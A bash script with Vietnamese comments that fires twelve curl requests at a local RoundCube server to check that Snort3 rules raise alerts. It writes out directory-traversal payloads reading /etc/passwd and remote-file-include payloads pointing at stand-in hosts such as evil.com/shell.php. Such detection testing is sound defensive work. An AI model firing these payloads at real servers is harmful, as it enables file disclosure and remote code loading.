#!/bin/bash
# ============================================================
# Test Cases cho Snort3 Community Rules Detection
# Target: RoundCube server tại localhost:81
# Dashboard: localhost:82
# ============================================================
# Chạy: bash test_snort_rules.sh
# Sau khi chạy, chờ ~10 giây rồi vào localhost:82 xem Alerts
# ============================================================

TARGET="http://localhost:81"
echo "===== SNORT3 RULES TEST CASES ====="
echo "Target: $TARGET"
echo ""

# -----------------------------------------------------------
# TEST 1: SID:1122 - /etc/passwd access attempt
# Rule: SERVER-WEBAPP /etc/passwd file access attempt
# Classtype: attempted-recon (MEDIUM)
# Content: "/etc/passwd" trong URI
# -----------------------------------------------------------
echo "[TEST 1] SID:1122 - /etc/passwd access (attempted-recon)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/etc/passwd"
echo ""

# -----------------------------------------------------------
# TEST 2: SID:848 - view-source directory traversal
# Rule: SERVER-WEBAPP view-source directory traversal
# Classtype: web-application-attack (HIGH)
# Content: "/view-source" + "../" trong URI
# -----------------------------------------------------------
echo "[TEST 2] SID:848 - view-source directory traversal (web-application-attack)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/view-source/../../../etc/passwd"
echo ""

# -----------------------------------------------------------
# TEST 3: SID:2002 - PHP remote include path attempt
# Rule: SERVER-WEBAPP remote include path attempt
# Classtype: web-application-attack (HIGH)
# Content: ".php" + "path=" + pcre: path=(http|https|ftp)
# -----------------------------------------------------------
echo "[TEST 3] SID:2002 - PHP remote include (web-application-attack)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/index.php?path=http://evil.com/shell.txt"
echo ""

# -----------------------------------------------------------
# TEST 4: SID:806 - YaBB directory traversal
# Rule: SERVER-WEBAPP yabb directory traversal attempt
# Classtype: attempted-recon (MEDIUM)
# Content: "/YaBB" + "../"
# -----------------------------------------------------------
echo "[TEST 4] SID:806 - YaBB directory traversal (attempted-recon)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/YaBB/../../etc/passwd"
echo ""

# -----------------------------------------------------------
# TEST 5: SID:813 - webplus directory traversal
# Rule: SERVER-WEBAPP webplus directory traversal
# Classtype: web-application-attack (HIGH)
# Content: "/webplus?script" + "../"
# -----------------------------------------------------------
echo "[TEST 5] SID:813 - webplus directory traversal (web-application-attack)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/webplus?script=/../../../etc/passwd"
echo ""

# -----------------------------------------------------------
# TEST 6: SID:1072 - Lotus Domino directory traversal
# Rule: SERVER-WEBAPP Lotus Domino directory traversal
# Classtype: web-application-attack (HIGH)
# Content: ".nsf/" + "../"
# -----------------------------------------------------------
echo "[TEST 6] SID:1072 - Lotus Domino directory traversal (web-application-attack)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/names.nsf/../../../etc/passwd"
echo ""

# -----------------------------------------------------------
# TEST 7: SID:1093 - cached_feed.cgi directory traversal
# Rule: SERVER-WEBAPP cached_feed.cgi moreover shopping cart directory traversal
# Classtype: web-application-attack (HIGH)
# Content: "/cached_feed.cgi" + "../"
# -----------------------------------------------------------
echo "[TEST 7] SID:1093 - cached_feed.cgi traversal (web-application-attack)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/cached_feed.cgi?../../etc/passwd"
echo ""

# -----------------------------------------------------------
# TEST 8: Generic path traversal attempts
# Nhiều rules có content "../" sẽ match
# -----------------------------------------------------------
echo "[TEST 8] Generic directory traversal (../../../)"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/..%2F..%2F..%2Fetc%2Fpasswd"
echo ""

# -----------------------------------------------------------
# TEST 9: POST với malicious body - PHP include
# Trigger rules kiểm tra http_client_body
# -----------------------------------------------------------
echo "[TEST 9] POST with PHP include path in body"
curl -s -o /dev/null -w "HTTP %{http_code}" -X POST "$TARGET/index.php" \
  -d "path=http://evil.com/shell.php&action=include"
echo ""

# -----------------------------------------------------------
# TEST 10: POST login attempt (normal - should NOT alert)
# Đây là traffic bình thường, KHÔNG nên tạo alert
# -----------------------------------------------------------
echo "[TEST 10] Normal POST login (should NOT trigger alert)"
curl -s -o /dev/null -w "HTTP %{http_code}" -X POST "$TARGET/?_task=login&_action=login" \
  -d "_user=testuser&_pass=testpass&_task=login&_action=login"
echo ""

# -----------------------------------------------------------
# TEST 11: Remote file include variants
# -----------------------------------------------------------
echo "[TEST 11] Remote file include variant"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/page.php?path=https://malicious.com/backdoor.txt"
echo ""

# -----------------------------------------------------------
# TEST 12: Multiple traversal patterns in single request
# -----------------------------------------------------------
echo "[TEST 12] Multiple traversal patterns"
curl -s -o /dev/null -w "HTTP %{http_code}" "$TARGET/view-source/..%2f..%2f..%2f/YaBB/../../../names.nsf/../etc/passwd"
echo ""

echo ""
echo "===== TEST COMPLETE ====="
echo "Chờ ~10 giây để Zeek ghi log, sau đó mở:"
echo "  http://localhost:82 -> IDS Alerts tab"
echo ""
echo "Kết quả mong đợi:"
echo "  - TEST 1:  SID:1122  /etc/passwd access        [MEDIUM]"
echo "  - TEST 2:  SID:848   view-source traversal      [HIGH]"
echo "  - TEST 3:  SID:2002  PHP remote include          [HIGH]"
echo "  - TEST 4:  SID:806   YaBB traversal              [MEDIUM]"
echo "  - TEST 5:  SID:813   webplus traversal           [HIGH]"
echo "  - TEST 6:  SID:1072  Lotus Domino traversal      [HIGH]"
echo "  - TEST 7:  SID:1093  cached_feed.cgi traversal   [HIGH]"
echo "  - TEST 8:  Có thể match nhiều rules traversal"
echo "  - TEST 9:  SID:2002  PHP include qua POST body   [HIGH]"
echo "  - TEST 10: KHÔNG alert (traffic bình thường)"
echo "  - TEST 11: SID:2002  Remote file include          [HIGH]"
echo "  - TEST 12: Nhiều alerts (multiple patterns)"
